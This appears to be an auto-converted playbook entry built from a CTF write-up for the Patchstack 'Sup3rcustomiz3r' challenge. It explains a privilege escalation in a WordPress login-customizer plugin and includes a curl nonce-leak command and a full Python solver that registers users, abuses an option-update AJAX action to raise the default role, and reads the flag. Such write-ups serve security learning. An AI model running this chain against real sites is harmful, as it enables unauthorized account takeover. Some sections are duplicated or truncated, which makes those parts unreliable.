---
id: challenge-sup3rcustomiz3r-93b53b
name: Sup3rcustomiz3r
description: 11 solves / 775 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: misc
triggers: [sup3rcustomiz3r, encoding, patchstack alliance ctf s 02 e 01]
tools: [curl, python, file, docker]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-9145fc729d55
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Sup3rcustomiz3r

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-9145fc729d55.json` (`TECH-F6D17A446447CCB6`)
**Source validation:** `imported`

## When to use

- Sup3rcustomiz3r
- encoding
- Patchstack Alliance CTF S 02 E 01

## Steps

### 1. Enumeration

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site only installed plugin login-customizer. Let's read this plugin's source code! First off, what's our objective in this challenge? Where's the flag? After a quick look into the plugin source code, we can see that there's an unauthenticated AJAX action, patchstack_get_the_flag. This AJAX action has a callback

```bash
add_action("wp_ajax_nopriv_patchstack_get_the_flag", "get_the_flag");
add_action("wp_ajax_patchstack_get_the_flag", "get_the_flag");

function get_the_flag()
{
    $user = wp_get_current_user();
    $allowed_roles = ["administrator", "author", "contributor"];
    if (array_intersect($allowed_roles, $user->roles)) {
        $value = file_get_contents('/flag.txt');
        wp_send_json_success(["value" => $value]);
    } else {
        wp_send_json_error("Unauthorized");
    }
}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r)-[2025.02.24|21:51:38(HKT)] └> file attachment.zip attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r)-[2025.02.24|21:51:39(HKT)] └> unzip attachment.zip Archive: attachment.zip creating: server-given/ inflating: server-given/deploy.sh inflating: server-given/Makefile creating: server-given/challenge-custom/ [...] inflat

### 2. Enumeration (command 2)

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site only installed plugin login-customizer. Let's read this plugin's source code! First off, what's our objective in this challenge? Where's the flag? After a quick look into the plugin source code, we can see that there's an unauthenticated AJAX action, patchstack_get_the_flag. This AJAX action has a callback

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r)-[2025.02.26|13:55:53(HKT)]
└> curl -s --get http://{target_ip}:9193/ --data 'preview=anything' | grep '_ldAdminNounce = '
var _customizePartialRefreshExports = "";var _ldAdminNounce = c0c063cb50"
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r)-[2025.02.24|21:51:38(HKT)] └> file attachment.zip attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r)-[2025.02.24|21:51:39(HKT)] └> unzip attachment.zip Archive: attachment.zip creating: server-given/ inflating: server-given/deploy.sh inflating: server-given/Makefile creating: server-given/challenge-custom/ [...] inflat

### 3. Exploitation

Armed with above information, we can get the flag via the following steps: 1. Register a new user via unauthenticated AJAX action login_register_user (Role subscriber) 2. Login to that new user and get a valid nonce that binds to action login-customizer-admin via sending a GET request to / with parameter preview 3. Using the valid nonce, update default_role option's value to any mid-level or above privilege role, such as administrator, via authenticated AJAX action login_customizer_set_option 4.

```python
#!/usr/bin/env python3
import re._compiler
import requests
import random
import string
import re
from bs4 import BeautifulSoup

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.LOGIN_ENDPOINT = '/wp-login.php'
        self.NONCE_REGEX_PATTERN = re.compile(r'var\s_ldAdminNounce\s=\s([0-9a-f]+)')
        self.AJAX_ENDPOINT = '/wp-admin/admin-ajax.php'
        self.UPDATE_OPTION_NAME = 'default_role'
        self.UPDATE_OPTION_VALUE = 'author'
        self.REGISTER_AJAX_ACTION = 'login_register_user'
        self.UPDATE_OPTION_AJAX_ACTION = 'login_customizer_set_option'
        self.GET_FLAG_AJAX_ACTION = 'patchstack_get_the_flag'
        self.newSession()

    @staticmethod
    def generateRandomString(length, isUsingSpecialCharacters=False):
        if isUsingSpecialCharacters:
            return ''.join(random.choice(string.ascii_letters + string.digits + string.punctuation) for _ in range(length))
        return ''.join(random.choice(string.ascii_letters) for _ in range(length))

    def newSession(self):
        self.session = requests.Session()
        self.randomUsername = Solver.generateRandomString(32)
        self.randomEmail = Solver.generateRandomString(10) + '@' + Solver.generateRandomString(10) + '.' + Solver.generateRandomString(10)
        self.randomPassword = Solver.generateRandomString(32, isUsingSpecialCharacters=True)

    def register(self):
        data = {
            'action': self.REGISTER_AJAX_ACTION,
            'username': self.randomUsername,
            'email': self.randomEmail,
            'password': self.randomPassword
        }
        jsonResponse = self.session.post(f'{self.baseUrl}{self.AJAX_ENDPOINT}', data=data).json()
        if jsonResponse == 0:
            print(f'[-] Unable to register a new account')
            exit(0)

    def login(self):
        data = {
            'log': self.randomUsername,
            'pwd': self.randomPassword
        }
        responseText = self.session.post(f'{self.baseUrl}{self.LOGIN_ENDPOINT}', data=data).text
        if 'Error:' in responseText:
            print('[-] Unable to login')
            exit(0)

    def getAjaxNonce(self):
        parameter = { 'preview': 'anything' }
        soup = BeautifulSoup(self.session.get(self.baseUrl, params=parameter).text, 'html.parser')
        nonceScriptElementText = soup.findAll('script')[-1].text

        match = self.NONCE_REGEX_PATTERN.search(nonceScriptElementText)
        if match is None:
            print('[-] Unable to get the AJAX nonce')
            exit(0)

        nonce = match.group(1)
        print(f'[+] AJAX nonce: {nonce}')
        return nonce
    
    def updateDefaultRoleOption(self, nonce):
        data = {
            'action': self.UPDATE_OPTION_AJAX_ACTION,
            '_wpnonce': nonce,
            'option': self.UPDATE_OPTION_NAME,
            'value': self.UPDATE_OPTION_VALUE
        }
        responseJson = self.session.post(f'{self.baseUrl}{self.AJAX_ENDPOINT}', data=data).json()
        if responseJson == 0:
            print(f'[-] Unable to update option `{self.UPDATE_OPTION_NAME}`')
            exit(0)

    def getFlag(self):
        parameter = { 'action': self.GET_FLAG_AJAX_ACTION }
        jsonResponse = self.session.get(f'{self.baseUrl}{self.AJAX_ENDPOINT}', params=parameter).json()
        if jsonResponse['data'] == 'Unauthorized':
            print('[-] Our role is not at least mid-level privilege')
            exit(0)

        flag = jsonResponse['data']['value']
        print(f'[+] Flag: {flag}')

    def solve(self):
        self.register()
        self.login()

        nonce = self.getAjaxNonce()
        self.updateDefaultRoleOption(nonce)

        self.newSession()
        self.register()
        self.login()
        self.getFlag()

if __name__ == '__main__':
    baseUrl = 'http://{target_ip}:9193'
    solver = Solver(baseUrl)

    solver.solve()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r)-[2025.02.26|14:45:48(HKT)] └> python3 solve.py [+] AJAX nonce: 88c41977a5 [+] Flag: <REDACTED_FLAG>

## Placeholders to review

`S02E01`, `HKT`, `LOGIN_ENDPOINT`, `NONCE_REGEX_PATTERN`, `AJAX_ENDPOINT`, `UPDATE_OPTION_NAME`, `UPDATE_OPTION_VALUE`, `REGISTER_AJAX_ACTION`, `UPDATE_OPTION_AJAX_ACTION`, `GET_FLAG_AJAX_ACTION`, `AJAX`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
